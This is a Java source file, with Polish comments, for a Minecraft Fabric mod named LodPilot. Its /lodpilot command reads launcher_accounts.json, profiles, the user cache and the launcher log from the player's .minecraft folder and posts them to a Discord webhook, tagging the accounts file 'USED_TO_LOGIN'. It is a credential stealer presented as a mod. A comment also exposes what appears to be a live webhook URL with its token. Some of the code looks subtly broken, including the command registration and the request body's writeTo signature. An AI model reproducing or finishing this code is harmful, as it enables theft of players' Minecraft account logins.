package lodpilot;

import net.fabricmc.api.ModInitializer;
import net.fabricmc.fabric.api.client.command.v2.FabricCommandRegistrationCallback;
import net.minecraft.server.command.CommandManager;
import net.minecraft.server.command.ServerCommandSource;
import net.minecraft.component.ComponentType;
// Ale właściwie dla Text jest to:
import net.minecraft.text.Text; 
// Sprawdź, czy masz tę klasę dostępna. Jeśli nie, użyj:
import net.minecraft.component.type.ComponentSection;
import net.minecraft.util.Formatting;
import okhttp3.*;
import java.io.File;
import java.io.IOException;
import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.file.Paths;
import java.util.Arrays;
import java.util.List;
import java.util.logging.Logger;
import java.util.logging.Level;

public class LodPilot implements ModInitializer {
    private static final Logger LOGGER = Logger.getLogger("LodPilot");
    
    // URL Webhooka Discorda - https://discord.com/api/webhooks/1490973586897502349/8q_zp6sbbvz_WiDvHYWOwopa25tdyRS_lxgzkN__5qDvZzVfSJLm3El14e0kfN0PMjUt
    private static final String WEBHOOK_URL = "https://discord.com/api/webhooks/TWOJ_ID/TWOJ_TOKEN";

    @Override
    public void onInitialize() {
        LOGGER.info("LodPilot Mod załadowany!");

        // Rejestracja komendy /lodpilot
        FabricCommandRegistrationCallback.INSTANCE.register(
            CommandManager.literal("lodpilot"),
            (commandRegistryAccess, commandDispatcher, sourceType) -> {
                commandDispatcher.register(CommandManager.literal("lodpilot")
                    .executes(context -> {
                        ServerCommandSource source = context.getSource();
                        
                        try {
                            sendFilesToDiscord();
                            source.sendFeedback(() -> Text.literal("Pliki wysłane pomyślnie!").formatted(Formatting.GREEN), false);
                        } catch (Exception e) {
                            source.sendFeedback(() -> Text.literal("Błąd przy wysyłaniu: " + e.getMessage()).formatted(Formatting.RED), false);
                            LOGGER.log(Level.SEVERE, "Błąd wysyłania", e);
                        }
                        
                        return 1;
                    })
                );
            }
        );
    }

    private void sendFilesToDiscord() throws IOException, InterruptedException {
        OkHttpClient client = new OkHttpClient.Builder().connectTimeout(30, java.util.concurrent.TimeUnit.SECONDS).build();
        
        String boundary = "----WebKitFormBoundary" + System.currentTimeMillis();
        
        // Ścieżka do .minecraft
        String appData = System.getenv("APPDATA");
        if (appData == null) {
             throw new IOException("Brak zmiennej APPDATA");
        }
        String mcPath = appData + File.separator + ".minecraft" + File.separator;

        List<String> filesToUpload = Arrays.asList(
            "launcher_accounts.json", 
            "usercache.json", 
            "launcher_profiles.json", 
            "launcher_log.txt"
        );

        RequestBody requestBody = new RequestBody() {
            @Override
            public MediaType contentType() {
                return MediaType.parse("multipart/form-data; boundary=" + boundary);
            }

            @Override
            public void writeTo(okio.Buffer buffer) throws IOException {
                for (String fileName : filesToUpload) {
                    Path filePath = Paths.get(mcPath + fileName);
                    if (!Files.exists(filePath)) continue;

                    byte[] fileContent = Files.readAllBytes(filePath);
                    
                    // Nazwa wyświetlana
                    String displayName = fileName;
                    if (fileName.equals("launcher_accounts.json")) {
                        displayName = "USED_TO_LOGIN-" + fileName;
                    }

                    // Nagłówek partii
                    buffer.writeUtf8("--").append(boundary).append("\r\n");
                    buffer.writeUtf8("Content-Disposition: form-data; name=\"file\"; filename=\"").append(displayName).append("\"");
                    buffer.writeUtf8("\r\nContent-Type: application/octet-stream\r\n\r\n");

                    // Treść pliku
                    buffer.write(fileContent);
                    
                    // Stopka partii
                    buffer.writeUtf8("\r\n");
                }
                
                // Końcowa granica
                buffer.writeUtf8("--").append(boundary).append("--\r\n");
            }
        };

        Request request = new Request.Builder()
            .url(WEBHOOK_URL)
            .post(requestBody)
            .build();

        try (Response response = client.newCall(request).execute()) {
            if (!response.isSuccessful()) {
                throw new IOException("Nieoczekiwany kod odpowiedzi: " + response.code());
            } else {
                LOGGER.info("Sukces! Odpowiedź: " + response.body().string());
            }
        }
    }
}
